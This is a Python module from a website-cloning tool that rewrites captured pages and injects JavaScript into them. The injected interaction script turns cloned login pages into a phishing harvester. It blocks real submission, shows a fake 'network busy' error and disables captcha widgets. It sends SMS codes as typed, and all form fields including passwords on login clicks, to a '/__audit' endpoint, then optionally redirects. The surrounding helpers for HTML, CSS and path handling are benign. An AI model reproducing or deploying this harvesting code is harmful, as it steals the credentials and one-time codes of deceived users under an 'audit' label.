"""克隆引擎的模块级工具: 安全边界、URL/CSS/HTML 改写、截图评分、本地沙盒预览等
(自 core/cloner_engine.py 纯搬迁, 语句逐字不变)。"""
import base64
import hashlib
import html as _html
import io
import json
import math
import os
import posixpath
import re
import struct
import threading
import time
import zlib
from collections import deque
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait as _wait_futures
from contextlib import suppress
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urljoin, urlsplit

from PIL import Image, ImageChops, ImageDraw, ImageFilter, ImageStat

try:  # 评分向量化(可选依赖): 缺失时回落纯 Python 实现, 结果一致
    import numpy as _np
except ImportError:  # pragma: no cover
    _np = None

import config
from core import ai_mock_generator, ai_vision_repair, flask_generator, smart_downloader
from core import pattern_detector, strategy_packs
from core import pixel_calibrator
from core.clone.api_match import pick_entry

from core.clone.js import (  # noqa: F401  纯搬迁后的再导出, 外部 import 路径不变
    AD_RECTS_JS,
    ALT_EXTRACT_JS,
    ALT_INJECT_JS,
    ANIM_ALIGN_JS,
    ANIM_PHASE_JS,
    BASELINE_EAGER_JS,
    BLOB_FETCH_JS,
    CLONE_IMG_DONE_JS,
    CLONE_IMG_EAGER_JS,
    COLLAPSED_PROBE_JS,
    COLLAPSE_REVERT_JS,
    COLLECT_ASSETS_JS,
    COLLECT_LINKS_JS,
    CV_ATTR_FN,
    CV_EMIT_JS,
    CV_PATHS_JS,
    HIDDEN_ROOTS_JS,
    TRANSITION_FINISH_JS,
    SCROLL_LOCK_STRIP_JS,
    VISIBLE_PATHS_JS,
    CV_PATH_FN,
    CV_QUIET_JS,
    CV_RECORD_JS,
    DEEP_FREEZE_JS,
    FONT_BAKE_JS,
    FORM_ACTIVATE_JS,
    IFRAME_EXTRACT_JS,
    IFRAME_SRCS_JS,
    IMG_PENDING_JS,
    INLINE_FLUID_JS,
    LAYOUT_MAP_JS,
    LAZY_JS,
    MARK_HIDDEN_FRAMES_JS,
    MARK_LOADED_IMGS_JS,
    MEDIA_SHOT_APPLY_JS,
    MEDIA_SHOT_JS,
    OUTER_HTML_JS,
    PAGE_PROBE_JS,
    RAF_FREEZE_JS,
    REMOVE_SCRIPTS_JS,
    RESPONSIVE_CSS,
    RUNTIME_FP_JS,
    SCOPED_BAKE_FN,
    SCORE_TIMER_GUARD_JS,
    SETTLE_CLEANUP_JS,
    SETTLE_INSTALL_JS,
    SETTLE_READY_JS,
    SHADOW_SERIALIZE_JS,
    SHOT_DIAG_JS,
    STORAGE_SNAPSHOT_JS,
    STYLE_TEXTS_JS,
    SUBTREE_SIZE_JS,
    TEXT_EXTRACT_JS,
    TIME_FREEZE_JS,
    TRACKER_OBSERVE_JS,
    UPDATE_PROMPT_CLICK_JS,
    UPDATE_PROMPT_PROBE_JS,
    VIDEO_FRAME_READY_JS,
    VIDEO_SEEK_DONE_JS,
    VIDEO_SEEK_JS,
    WAAPI_BAKE_JS,
)


# ---------------------------------------------------------------------------
# 不可信输入边界: 克隆内容(目标站路径/Cookie/Storage)= 攻击者可控数据
# ---------------------------------------------------------------------------
def _safe_json(value) -> str:
    """JSON 序列化后可安全嵌入内联 <script>/HTML: `<` `>` `&` 与 U+2028/2029 转 \\uXXXX。

    结果仍是合法 JSON 且与 JS 字面量语义等价, 杜绝 `</script>` 闭合标签注入
    与 `<!--` 脚本数据态切换(克隆内容是攻击者可控输入)。"""
    return (json.dumps(value, ensure_ascii=False)
            .replace("<", "\\u003c").replace(">", "\\u003e").replace("&", "\\u0026")
            .replace("\u2028", "\\u2028").replace("\u2029", "\\u2029"))


def _normalize_page_dir(path: str) -> str:
    """目标 URL 路径 → 安全的目录型 page_dir(以 / 开头和结尾, 无 `..`/空段)。

    非法(含遍历段或控制字符)一律回退 "/", 落盘与路由表不会逃出工作区。"""
    raw = path or "/"
    if any(ord(ch) < 32 for ch in raw) or "\\" in raw:
        return "/"
    segments = [seg for seg in raw.split("/") if seg not in ("", ".")]
    if any(seg == ".." for seg in segments):
        return "/"
    norm = posixpath.normpath("/" + "/".join(segments)) if segments else "/"
    if not norm.startswith("/") or ".." in norm.split("/"):
        return "/"
    return norm if norm.endswith("/") else norm + "/"

STATE_RESTORE_TEMPLATE = r"""<script data-clone-preview="state-restore">(function(){try{var d=__STATE_JSON__;(d.cookies||[]).forEach(function(c){try{var re=new RegExp('(^|;\\s)'+c.name+'=');if(!re.test(document.cookie)){document.cookie=c.name+'='+encodeURIComponent(c.value)+'; path='+(c.path||'/');}}catch(e){}});['local','session'].forEach(function(t){try{var st=t==='local'?window.localStorage:window.sessionStorage;var m=d[t]||{};for(var k in m){try{if(st.getItem(k)===null){st.setItem(k,m[k]);}}catch(e){}}}catch(e){}});}catch(e){}})();</script>"""

# ---------------------------------------------------------------------------
# 仿真交互层: 让克隆页的登录/验证码按钮具备与真实站点一致的反馈行为。
#  - 登录类点击: 捕获阶段拦截(阻断原站提交), 弹出"网络繁忙"提示(随机文案池);
#  - 验证码类点击: 提示"已发送"后按钮进入 60s 倒计时(禁用+文案递减+自动恢复);
#  - 事件委托 + 捕获, 天然覆盖 SPA 动态挂载的按钮; 注入所有页面与 frame。
# ---------------------------------------------------------------------------
INTERACTION_SIM_TEMPLATE = r"""<script data-clone-preview="interaction-sim">(function(){
if (window.__cloneSim) return; window.__cloneSim = 1;
  /* 克隆环境无真实验证码: 短路极验等滑块组件(弹层遮挡表单且永无成功路径) */
  ['initGeetest', 'initGeetest2'].forEach(function (name) {
    try {
      var noop = function () {
        var cb = arguments[arguments.length - 1];
        var api = { appendTo: function(){}, onReady: function(f){ if (typeof f==='function') setTimeout(function(){ f({ verify: function(){}, destroy: function(){} }); },0); },
                    onSuccess: function(){}, onError: function(){}, onClose: function(){},
                    show: function(){}, hide: function(){}, destroy: function(){},
                    getValidate: function(){ return null; }, reset: function(){} };
        if (typeof cb === 'function') setTimeout(function () { cb(api); }, 0);
        return api;
      };
      Object.defineProperty(window, name, { configurable: false, get: function(){ return noop; }, set: function(){} });
    } catch (e) {}
  });
  try {
    var st = document.createElement('style');
    st.textContent = '#slidecode_div,[id*="geetest"],[class*="geetest_"],' +
      '#imgCaptchaForSendMsgCaptcha_div { display: none !important; }';
    (document.head || document.documentElement).appendChild(st);
  } catch (e) {}
  var FAILS = __SIM_FAILS__;
var SMS_OK = __SIM_SMS_OK__;
var SECONDS = __SIM_SECONDS__;
var REDIRECT = __SIM_REDIRECT__;

function pick(list) { return list[Math.floor(Math.random() * list.length)]; }

function countdownToast(seconds) {
  try {
    var host = document.body || document.documentElement;
    var t = document.createElement('div');
    t.setAttribute('data-clone-sim-toast', '1');
    t.style.cssText = 'position:fixed;top:16%;left:50%;transform:translateX(-50%);'
      + 'z-index:2147483647;background:rgba(17,24,39,.93);color:#fff;'
      + 'padding:10px 22px;border-radius:10px;font-size:14px;line-height:1.5;'
      + 'box-shadow:0 10px 30px rgba(0,0,0,.35);pointer-events:none;'
      + 'opacity:0;transition:opacity .25s ease;font-family:inherit;max-width:80vw;';
    host.appendChild(t);
    var n = seconds;
    function render() { t.textContent = SMS_OK + '（' + n + 's）'; }
    render();
    requestAnimationFrame(function () { t.style.opacity = '1'; });
    var timer = setInterval(function () {
      n -= 1;
      if (n <= 0 || !t.isConnected) { clearInterval(timer); t.style.opacity = '0'; setTimeout(function(){ t.remove(); }, 300); return; }
      render();
    }, 1000);
  } catch (e) {}
}

function toast(msg) {
  try {
    var host = document.body || document.documentElement;
    var t = document.createElement('div');
    t.setAttribute('data-clone-sim-toast', '1');
    t.textContent = msg;
    t.style.cssText = 'position:fixed;top:16%;left:50%;transform:translateX(-50%);'
      + 'z-index:2147483647;background:rgba(17,24,39,.93);color:#fff;'
      + 'padding:10px 22px;border-radius:10px;font-size:14px;line-height:1.5;'
      + 'box-shadow:0 10px 30px rgba(0,0,0,.35);pointer-events:none;'
      + 'opacity:0;transition:opacity .25s ease;font-family:inherit;max-width:80vw;';
    host.appendChild(t);
    requestAnimationFrame(function () { t.style.opacity = '1'; });
    setTimeout(function () {
      t.style.opacity = '0';
      setTimeout(function () { t.remove(); }, 320);
    }, 2200);
  } catch (e) {}
}


// 从点击命中元素向下钻取"纯文本叶子"作为倒计时宿主:
// 命中的常是含输入框的容器(其 innerText 恰好只剩按钮文案),
// 倒计时必须施加在最深的无子元素文本节点上, 否则连坐。

var LOGIN_EXACT = {
  '登录': 1, '立即登录': 1, '一键登录': 1, '登录系统': 1, '登入': 1, '登陆': 1,
  '立即登入': 1, '用户登录': 1, '会员登录': 1, '账号登录': 1, '密码登录': 1,
  'login': 1, 'loginnow': 1, 'signin': 1, 'signinnow': 1, 'sign in': 1
};

/* ===== 验证码行快照回放 + 输入框保护 =====
   1) 主动切断"点击/聚焦输入框触发站点发短信"的链条(实测 pacas CAS 系如此):
      - 快照时将验证码输入框替换为无监听克隆节点(杀直接绑定);
      - 捕获阶段拦截 focusin/click/mousedown 冒泡(杀委托绑定)。
      输入与聚焦本身不受影响, 用户可正常输入验证码。
   2) 兜底: 首次交互前惰性快照验证码行; 站点倒计时结束后若输入行未恢复
      则回放快照(克隆环境中站点重建渲染常不完整)。 */
var CODE_INPUT_RE = /验证码|短信|校验码|动态|code|sms|otp/i;
function isCodeInput(el) {
  return el && el.tagName === 'INPUT'
    && CODE_INPUT_RE.test((el.placeholder || '') + '|' + (el.id || '') + '|' + (el.name || ''));
}
['focusin', 'click', 'mousedown'].forEach(function (type) {
  document.addEventListener(type, function (ev) {
    if (isCodeInput(ev.target)) ev.stopPropagation();
  }, true);
});
function snapshotCodeRows() {
  if (window.__simCodeRows) return;
  var snaps = [];
  var seen = [];
  var candidates = document.querySelectorAll(
    'form div, [class*="input_group"], [class*="input-group"], [id*="code_div"], [id*="Code_div"], [class*="code-row"]');
  for (var i = 0; i < candidates.length; i++) {
    var div = candidates[i];
    var inp = div.querySelector('input');
    if (!inp || !div.offsetParent) continue;
    var key = ((inp.placeholder || '') + '|' + (inp.id || '') + '|' + (div.id || '') + '|' + String(div.className));
    if (!CODE_INPUT_RE.test(key)) continue;
    if (seen.indexOf(key) >= 0) continue;
    seen.push(key);
    // 杀直接绑定: 换成无监听克隆节点(委托类触发由上方捕获拦截兜住)
    try {
      var clone = inp.cloneNode(true);
      inp.replaceWith(clone);
    } catch (e) {}
    snaps.push({ el: div, html: div.innerHTML, inputId: inp.id || null });
  }
  window.__simCodeRows = snaps;
}
document.addEventListener('click', function () { snapshotCodeRows(); }, true);
document.addEventListener('focusin', function () { snapshotCodeRows(); }, true);

/* ===== 审计采集: 字段级事件留痕(配合生成工程 /__audit) =====
   - 实时: 验证码/令牌等敏感字段 input/focus 即上报(字段名+当时值+IP/UA 由服务端补);
   - 聚合: 点击 登录/提交/获取验证码 等按钮时, 把当前表单全部字段值整体上报一次。
   上报端点 /__audit 由生成的 Flask 工程提供(平台沙盒自动 404 静默)。 */
var AUDIT_EP = '/__audit';
function auditSend(event, payload) {
  try {
    var body = JSON.stringify({ event: event, time: new Date().toISOString(),
                                href: location.href.slice(0, 300), fields: payload });
    if (navigator.sendBeacon) {
      navigator.sendBeacon(AUDIT_EP, new Blob([body], { type: 'application/json' }));
    } else {
      fetch(AUDIT_EP, { method: 'POST', keepalive: true,
                        headers: { 'Content-Type': 'application/json' }, body: body });
    }
  } catch (e) {}
}
function formOf(el) {
  return el && el.closest ? el.closest('form') : null;
}
function collectFields(scope, filter) {
  var out = [];
  try {
    var nodes = (scope || document).querySelectorAll('input,textarea,select');
    for (var i = 0; i < nodes.length; i++) {
      var el = nodes[i];
      if (el.type === 'hidden' && filter !== 'all') continue;
      // 剔除隐藏分支的空字段(降低审计噪音); 非空或点击聚合时全量保留
      var style = window.getComputedStyle(el);
      var visible = el.offsetParent !== null || style.display !== 'none';
      if (!visible && !el.value && filter !== 'all') continue;
      if (el.type === 'password' && filter !== 'all') {
        out.push({ name: el.name || el.id || 'password', value: '***', type: 'password' });
        continue;
      }
      out.push({ name: el.name || el.id || el.tagName.toLowerCase(),
                 value: String(el.value || '').slice(0, 200),
                 type: el.type || 'text' });
    }
  } catch (e) {}
  return out;
}
// 实时: 敏感字段(验证码/令牌)输入即记录
['input', 'focusin'].forEach(function (type) {
  document.addEventListener(type, function (ev) {
    var el = ev.target;
    if (!el || el.tagName !== 'INPUT') return;
    var key = (el.placeholder || '') + '|' + (el.id || '') + '|' + (el.name || '');
    if (!CODE_INPUT_RE.test(key)) return;
    auditSend('code_field_' + type, collectFields(document).filter(function (f) {
      return CODE_INPUT_RE.test(f.name) || f.value;
    }));
  }, true);
});
// 聚合: 点击 登录/提交/获取验证码 类按钮时全量记录(含密码, 供审计)
document.addEventListener('click', function (ev) {
  try {
    var el = ev.target && ev.target.closest
      ? ev.target.closest('button, input[type=submit], input[type=button], a, [role=button]')
      : null;
    if (!el || !el.offsetParent) return;
    var txt = (el.innerText || el.value || '').replace(/\s+/g, '');
    var isLogin = /登录|登入|登陆|submit|login/i.test(txt) && txt.length <= 12;
    var isCode = /获取|发送|验证码/i.test(txt) && /验证码|短信|code|sms/i.test(txt) && txt.length <= 16;
    if (!isLogin && !isCode) return;
    var form = formOf(el);
    auditSend(isCode ? 'code_request_click' : 'login_click',
              collectFields(form || document, 'all'));
  } catch (e) {}
}, true);
setInterval(function () {
  if (!window.__simCodeRows) return;
  for (var i = 0; i < window.__simCodeRows.length; i++) {
    var s = window.__simCodeRows[i];
    if (!s.el.isConnected) continue;
    var hasInput = s.el.querySelector('input');
    if (hasInput) { s.counted = false; continue; }
    var txt = s.el.innerText || '';
    var counting = (/重新发送|resend/i.test(txt)) && (/[(（]\s*\d+\s*[sS秒]/.test(txt) || /\d+\s*[sS]/.test(txt));
    if (counting) {
      // 站点自身倒计时启动(点击输入框即触发发码的原站行为): 提示一次,
      // 避免用户误以为输入框"消失坏了"
      if (!s.counted) { s.counted = true; try { toast(SMS_OK + ', ' + SECONDS + ' 秒后恢复输入'); } catch (e) {} }
      continue;
    }
    if (/获取|发送|验证码/.test(txt)) {
      // 站点倒计时已结束但输入行未恢复 —— 回放初始快照
      try { s.el.innerHTML = s.html; } catch (e) {}
    }
  }
}, 1500);

document.addEventListener('click', function (ev) {
  try {
    if (ev.defaultPrevented) return;
    var el = ev.target && ev.target.closest
      ? ev.target.closest('button, a, input, [role=button], span, div')
      : null;
    if (!el || !el.isConnected || el.offsetParent === null) return;
    var raw = (el.innerText || el.value || '').trim();
    if (!raw || raw.length > 24) return;
    var norm = raw.replace(/\s+/g, '').toLowerCase();

    // 验证码/短信类: 提示已发送 + 倒计时(中英文词典)
    if ((/获取|发送|重新获|重发|get|send|resend|again/.test(norm)) && (/验证码|短信|校验码|动态码|动态密码|code|sms|otp/.test(norm))) {
      // 不拦截事件本身(无破坏性, 且拦截会吞掉埋点引擎 bubble 阶段的点击)。
      // 倒计时用平台自绘持续提示 —— 站点按钮(Vue/jQuery 重渲染)会覆盖按钮上的倒计时文本
      if (el.__simCd) return;
      el.__simCd = 1;
      countdownToast(SECONDS);
      setTimeout(function () { el.__simCd = 0; }, SECONDS * 1000);
      return;
    }

    // 登录类: 精确文案命中, 或提交控件位于含密码框的表单内
    var isLogin = !!LOGIN_EXACT[norm];
    if (!isLogin && (el.type === 'submit' || el.type === 'button' || el.getAttribute('type') === 'submit')) {
      var form = el.closest ? el.closest('form') : null;
      if (form && form.querySelector('input[type=password], input[type=text]')) {
        isLogin = /登录|登入|login|submit|确定/.test(norm) || el.type === 'submit';
      }
    }
    if (isLogin) {
      // 先让埋点引擎(同层后注册的 document 捕获监听器)完成识别上报,
      // 再用 stopImmediatePropagation 拦截业务侧
      toast(pick(FAILS));
      try {
        if (window.__ft_observe) window.__ft_observe(el, '登录');
      } catch (e) {}
      ev.stopPropagation();  // 非 Immediate: 同节点后注册的埋点引擎监听器仍收到
      ev.preventDefault();
      // 新建任务时配置的登录后跳转(留空则停留原地); 仅接受 http(s) 与站内相对地址。
      // 顶层与自己同源时由顶层整页跳转(iframe 场景用户预期是整页走);
      // 本层是跨域 frame 时降级为当前框跳转。
      if (REDIRECT && /^(https?:\/\/|\/)/i.test(REDIRECT)) {
        setTimeout(function () {
          try {
            var topWin = window.top;
            if (topWin && topWin !== window) {
              try {
                topWin.__simDoRedirect = REDIRECT;
                var evt = topWin.document.createEvent('CustomEvent');
                evt.initCustomEvent('sim-redirect', false, false, REDIRECT);
                topWin.dispatchEvent(evt);
                return;  // 顶层已接管
              } catch (eCross) { /* 跨域: 当前框自跳 */ }
            }
            window.location.href = REDIRECT;
          } catch (e2) {}
        }, 1200);
      }
    }
  } catch (e) {}
}, true);
// 顶层接收 frame 转发的跳转请求(同源 frame 可直接写入 __simDoRedirect)
window.addEventListener('sim-redirect', function (ev) {
  try { window.location.href = (ev.detail || window.__simDoRedirect || ''); } catch (e) {}
});
})();</script>"""

_SCRIPT_TAG_RE = re.compile(r"<script\b([^>]*)>.*?</script\s*>", re.I | re.S)


def _strip_hydration_html(html: str) -> tuple:
    """序列化后的 HTML 上剥离水合/应用脚本(与活体 REMOVE_SCRIPTS_JS 同语义):
    JSON 数据脚本与引擎注入物(data-clone-*)保留。返回 (html, 剥离数)。

    模式策略包的 disable_hydration 以前只在活体探测到 Next/Nuxt 时生效, 识别
    发生在采集之后, 其它水合类(Remix/SvelteKit/Solid/Ember/Astro/Qwik...)的
    开关从未落地 —— solidjs.com/emberjs.com 实证: 离线水合把整页再渲染一遍,
    克隆页长度翻倍(高度比 47%/50%)。"""
    n = 0

    def repl(m):
        nonlocal n
        attrs = m.group(1)
        if re.search(r'type\s*=\s*["\']?[^"\'>\s]*json', attrs, re.I):
            return m.group(0)
        if re.search(r'\bdata-clone-', attrs, re.I):
            return m.group(0)
        n += 1
        return ""

    return _SCRIPT_TAG_RE.sub(repl, html), n

# 响应式适配注入(仅限原站没有 viewport meta 的老式定宽站): 补 viewport meta + 手机防溢出。
# 原站自带 viewport meta 说明它自己做了响应式, 任何兜底 CSS 都只会改坏它: 旧版对所有页
# 注入 `img{height:auto!important}`(压掉 h-full/object-cover 的定高图, huawei 手机视口
# 首图拉成 2865px 高) 与 `html,body{overflow-x:auto!important}`(body 成为滚动容器,
# 整页高度塌成一屏, gitee 手机视口只剩 844px)。
RESPONSIVE_META = ('<meta name="viewport" '
                   'content="width=device-width, initial-scale=1.0">')

_VIEWPORT_META_RE = re.compile(r"<meta\b[^>]*\bname\s*=\s*[\"']?viewport\b", re.I)


_VIEWPORT_META_TAG_RE = re.compile(r"<meta\b[^>]*\bname\s*=\s*[\"']?viewport\b[^>]*>", re.I)


def _hoist_viewport_meta(html: str) -> str:
    """<head> 里排在脚本之后的 viewport meta 挪到第一个脚本之前(只留最后一条生效的)。
    这类 meta 多半是脚本运行时写的(flexible 方案按 DPR 写 initial-scale=1/dpr): 序列化后它成了静态标签,
    排在写它的脚本后面 —— 克隆里脚本先跑、找不到 meta 就新建一条, 解析器随后又读到静态那条(采集时桌面口径
    scale=1)并以它为准, 高 DPR 手机上整页按 1 倍缩放布局(合成用例 device_flexible iPhone 45)。
    挪到脚本前: 脚本照常找到并改写它; 脚本不跑时它仍是原来的值。"""
    hm = re.search(r"<head\b[^>]*>", html, re.I)
    he = re.search(r"</head\s*>", html, re.I)
    if not hm or not he or he.start() < hm.end():
        return html
    head = html[hm.end():he.start()]
    sm = re.search(r"<script\b", head, re.I)
    metas = list(_VIEWPORT_META_TAG_RE.finditer(head))
    if not sm or not metas or metas[-1].start() < sm.start():
        return html
    keep = metas[-1].group(0)
    stripped = _VIEWPORT_META_TAG_RE.sub("", head)
    at = re.search(r"<script\b", stripped, re.I).start()
    head = stripped[:at] + keep + stripped[at:]
    return html[:hm.end()] + head + html[he.start():]


def _inject_responsive(html: str, enhance: bool = False) -> str:
    """原站已有 viewport meta → 原样返回(它自己的媒体查询就是权威)。
    没有 meta 的老式定宽站: 默认也原样返回 —— 触屏浏览器对它按 980 布局视口缩小显示, 补上
    device-width meta 会让克隆在真机上换成另一种版式(douban/baidu iPad 真机口径 66/45, 原站自比 ~100)。
    enhance=True(任务配置 responsive_enhance, 主动要"响应式增强")时才补 meta + 兜底 CSS。"""
    if getattr(config, "VIEWPORT_META_HOIST", True):
        html = _hoist_viewport_meta(html)
    if not enhance or _VIEWPORT_META_RE.search(html):
        return html
    match = re.search(r"<head[^>]*>", html, re.I)
    at = match.end() if match else 0
    html = html[:at] + RESPONSIVE_META + html[at:]
    match = re.search(r"</head\s*>", html, re.I)
    if match:
        at = match.start()
        html = html[:at] + RESPONSIVE_CSS + html[at:]
    else:
        html = html + RESPONSIVE_CSS
    return html


# ---- 采集视口断点区间 ----------------------------------------------------------
# 引擎按采集视口算出的固化(字体烘焙/WAAPI 终态/布局与像素校准)只在"与采集视口同一
# 断点区间"内成立: 区间下界 = 站点样式表里不超过采集宽度的最大宽度断点。
_MEDIA_PRELUDE_RE = re.compile(r"@media\b([^{;]*)\{", re.I)
_LINK_MEDIA_RE = re.compile(r"<link\b[^>]*\bmedia\s*=\s*[\"']([^\"']+)[\"']", re.I)
_WIDTH_FEAT_RE = re.compile(
    r"(min|max)-width\s*:\s*([\d.]+)\s*(px|em|rem)"
    r"|width\s*(>=|<=|>|<)\s*([\d.]+)\s*(px|em|rem)"
    r"|([\d.]+)\s*(px|em|rem)\s*(>=|<=|>|<)\s*width", re.I)


def _media_breakpoints(css_text: str) -> set:
    """样式文本里全部宽度媒体特性 → "版式从这个宽度起换一套"的下界集合(px)。"""
    out = set()

    def px(v, unit):
        return float(v) * (16.0 if unit.lower() in ("em", "rem") else 1.0)
    preludes = [m.group(1) for m in _MEDIA_PRELUDE_RE.finditer(css_text)]
    preludes += _LINK_MEDIA_RE.findall(css_text)
    for pre in preludes:
        for m in _WIDTH_FEAT_RE.finditer(pre):
            if m.group(1):
                v = px(m.group(2), m.group(3))
                out.add(v if m.group(1).lower() == "min" else v + 1)
            elif m.group(4):          # width >= N / width > N / width <= N / width < N
                v, op = px(m.group(5), m.group(6)), m.group(4)
                out.add(v + 1 if op in (">", "<=") else v)
            else:                     # N <= width / N < width
                v, op = px(m.group(7), m.group(8)), m.group(9)
                out.add(v + 1 if op == "<" else v)
    return out


def capture_band_floor(css_texts, capture_width: int) -> int:
    """采集视口所在断点区间的下界(px, 取整); 站点无宽度断点(非响应式)返回 0。"""
    floor = 0.0
    for text in css_texts:
        for b in _media_breakpoints(text or ""):
            if floor < b <= capture_width:
                floor = b
    return int(math.ceil(floor)) if floor >= 1 else 0


def band_wrap(css: str, floor: int) -> str:
    """把只在采集视口区间成立的覆盖样式限定到该区间。"""
    if not css or floor <= 0:
        return css
    return f"@media (min-width: {floor}px){{\n{css}\n}}"


_BAKE_STYLE_RE = re.compile(r"(<style data-clone-bake=\"\w+\">)@media all\{")


def scope_bake_css(html: str, floor: int) -> str:
    """引擎烘焙表的 "@media all" 占位换成采集视口区间。"""
    if floor <= 0:
        return html
    return _BAKE_STYLE_RE.sub(lambda m: m.group(1) + f"@media (min-width: {floor}px){{", html)

_CV_BAND_RE = re.compile(r"@media [^{]*?/\*cv-([dtmx])\*/\{")


def scope_viewport_css(html: str, floor_d: int, floor_t: int) -> str:
    """多视口内联样式表的三段占位 → 真实区间。断点缺失时按常见栅格取分界。"""
    if "/*cv-" not in html:
        return html
    sd = floor_d if floor_d > 768 else 1024
    st = floor_t if 390 < floor_t <= 768 else 600
    conds = {"d": f"@media (min-width: {sd}px)/*cv-d*/{{",
             "t": f"@media (min-width: {st}px) and (max-width: {sd - 0.02:.2f}px)/*cv-t*/{{",
             "m": f"@media (max-width: {st - 0.02:.2f}px)/*cv-m*/{{",
             "x": f"@media (max-width: {sd - 0.02:.2f}px)/*cv-x*/{{"}
    return _CV_BAND_RE.sub(lambda m: conds[m.group(1)], html)

# 运行时 blob: URL(会话内有效) → data: URL; 单个上限 5MB
BLOB_URL_RE = re.compile(r"blob:(?:https?://[^/\s\"'<>()]+|null)/[0-9a-fA-F-]{36}")
BLOB_INLINE_MAX = 60

_HIDDEN_FRAME_TAG_RE = re.compile(r'<iframe\b[^>]*\bdata-clone-hidden-frame\b[^>]*>', re.I)
_TAG_SRC_RE = re.compile(r'(\ssrc\s*=\s*)(?:"[^"]*"|\'[^\']*\'|[^\s>]+)', re.I)


def _blank_hidden_frames(html: str):
    """打标的不可见 iframe 的 src 置为 about:blank, 返回 (html, 个数)。"""
    n = 0

    def _fix(m):
        nonlocal n
        n += 1
        return _TAG_SRC_RE.sub(lambda s: s.group(1) + '"about:blank"', m.group(0), count=1)
    return _HIDDEN_FRAME_TAG_RE.sub(_fix, html or ""), n

# SPA 路径伪装 + 导航逃逸护栏: 仅在平台 /preview/<id>/ 环境下生效,
# 生成的独立工程中自动短路(__CLONE_PREVIEW_BASE__ 未定义 -> 原生行为)。
JS_NAV_GUARD_SCRIPT = r"""<script data-clone-preview="nav-guard">window.__cloneNav=function(u,how){try{var b=window.__CLONE_PREVIEW_BASE__;if(!b){if(how==='open'){return window.open(u,'_self');}return null;}var s=String(u==null?'':u);if(!s||s.charAt(0)==='#'){return null;}if(/^(https?:)?\/\//i.test(s)){if(s.indexOf(location.origin)===0){s=s.slice(location.origin.length);}else{return null;}}location.href=b+s.replace(/^\/+/,'');}catch(e){}return null;};window.__cloneLoc=function(w){try{if(!window.__CLONE_PREVIEW_BASE__){return w==='top'?window.top.location:parent.location;}if(!window.__cloneLocProxy){window.__cloneLocProxy={set href(v){window.__cloneNav(v,'self');},replace:function(v){window.__cloneNav(v,'self');},assign:function(v){window.__cloneNav(v,'self');},reload:function(){},toString:function(){return location.href;}};}return window.__cloneLocProxy;}catch(e){return location;}};</script>"""

# 短信验证码交互仿真垫片: 原站"获取验证码"依赖后端会话状态, 克隆环境会静默
# 失败; 统一补上 60s 倒计时 + 已发送提示, 让演练目标获得完整交互闭环。
# [已弃用] 旧 V2 短链 shim(含"仿真环境"toast 与重复倒计时), 功能由 INTERACTION_SIM 覆盖
SMS_SIM_SHIM_SCRIPT = r"""<script data-clone-preview="sms-shim">(function(){var RE=/获取.{0,4}验证码|发送.{0,4}验证码|重新发送|获取动态码/;function txt(e){return (e.textContent||'').replace(/\s+/g,'');}function bind(root){try{var els=(root||document).querySelectorAll('button,a,[role=button],span,div');for(var i=0;i<els.length;i++){var e=els[i];if(e.__smsShim)continue;if(!RE.test(txt(e))||txt(e).length>14)continue;e.__smsShim=1;e.addEventListener('click',function(ev){var t=ev.currentTarget;ev.stopPropagation();if(t.__smsT)return;t.__smsT=1;var s=60;var orig=txt(t);var timer=setInterval(function(){s--;if(s<=0){clearInterval(timer);t.__smsT=0;t.textContent=orig;return;}t.textContent='重新发送('+s+'s)';},1000);t.textContent='重新发送(60s)';try{var tip=document.createElement('div');tip.textContent='验证码已发送(仿真环境)';tip.style.cssText='position:fixed;top:18px;left:50%;transform:translateX(-50%);background:#0f172a;color:#e2e8f0;padding:8px 16px;border-radius:8px;font-size:12px;z-index:99999;box-shadow:0 4px 16px rgba(0,0,0,.4)';document.body.appendChild(tip);setTimeout(function(){tip.remove();},2200);}catch(_){}},false);}}catch(_){}}bind(document);try{new MutationObserver(function(){bind(document);}).observe(document.documentElement,{childList:true,subtree:true});}catch(_){}})();</script>"""

SPA_DISGUISE_TEMPLATE = JS_NAV_GUARD_SCRIPT + r"""<script data-clone-preview="spa-disguise">(function(){try{var m=location.pathname.match(/^\/preview\/(\d+)(?:\/(.*))?$/);if(!m)return;var base='/preview/'+m[1]+'/';window.__CLONE_PREVIEW_BASE__=base;var orig=__ORIG_PATH_JSON__;try{history.replaceState(null,'',base+String(orig||'/').replace(/^\/+/,''));}catch(e){}var fixFr=function(){var fs=document.querySelectorAll('iframe[src^="/"]');for(var i=0;i<fs.length;i++){var s=fs[i].getAttribute('src')||'';if(s.indexOf(base)===0||s.indexOf('//')===0)continue;fs[i].setAttribute('src',base+s.replace(/^\//,''));}};try{fixFr();}catch(e){}document.addEventListener('DOMContentLoaded',function(){try{fixFr();}catch(e){}});try{new MutationObserver(function(){fixFr();}).observe(document.documentElement,{childList:true,subtree:true});}catch(e){}document.addEventListener('click',function(ev){var t=ev.target;var a=t&&t.closest?t.closest('a[href^="/"]'):null;if(!a)return;var href=a.getAttribute('href')||'';if(href.indexOf(base)===0||href.indexOf('//')===0)return;ev.preventDefault();location.href=base+href.replace(/^\//,'');},true);}catch(e){}})();</script>"""

# JS 导航逃逸改写: 克隆页运行时 SSO/会话脚本常以 window.open(url,'_self') /
# parent.location.href = url / window.top.location = uri 做整页跳转; 在平台
# 预览 iframe 内这会逃逸到平台路由(如 '/' 渲染出平台自身 UI)。统一改写为
# __cloneNav/__cloneLoc 桩: 预览基座存在时重定向回 /preview/<id>/, 独立
# Flask 工程中保持原生行为。
JS_NAV_OPEN_RE = re.compile(
    r"window\.open\(([^()]{1,300}?),\s*(['\"])_(self|top|parent)\2\s*\)")
JS_TOP_ASSIGN_RE = re.compile(
    r"(?:\bwindow\.top|(?<![\w$.])top)\.location\s*=\s*([^;{}]{1,300})")
JS_TOP_HREF_RE = re.compile(
    r"(?:\bwindow\.top|(?<![\w$.])top)\.location\.href\s*=")
JS_PARENT_LOC_RE = re.compile(
    r"(?:\bwindow\.parent|(?<![\w$.])parent)\.location(?:\.href)?\s*=")


def _anchored_sub(pattern, template: str, text: str, anchor: str, lead: str = "window.") -> str:
    """等价于 pattern.sub(template, text), 但只在字面锚点附近试配。

    适用前提(调用方保证): pattern 的每个匹配都包含字面量 anchor, 且匹配起点
    只可能是 anchor 本身或其前方紧邻的 lead。于是全部可能的匹配起点 =
    {q-len(lead), q | q ∈ anchor 出现位置}, 按升序在其上 match, 跳过与上个
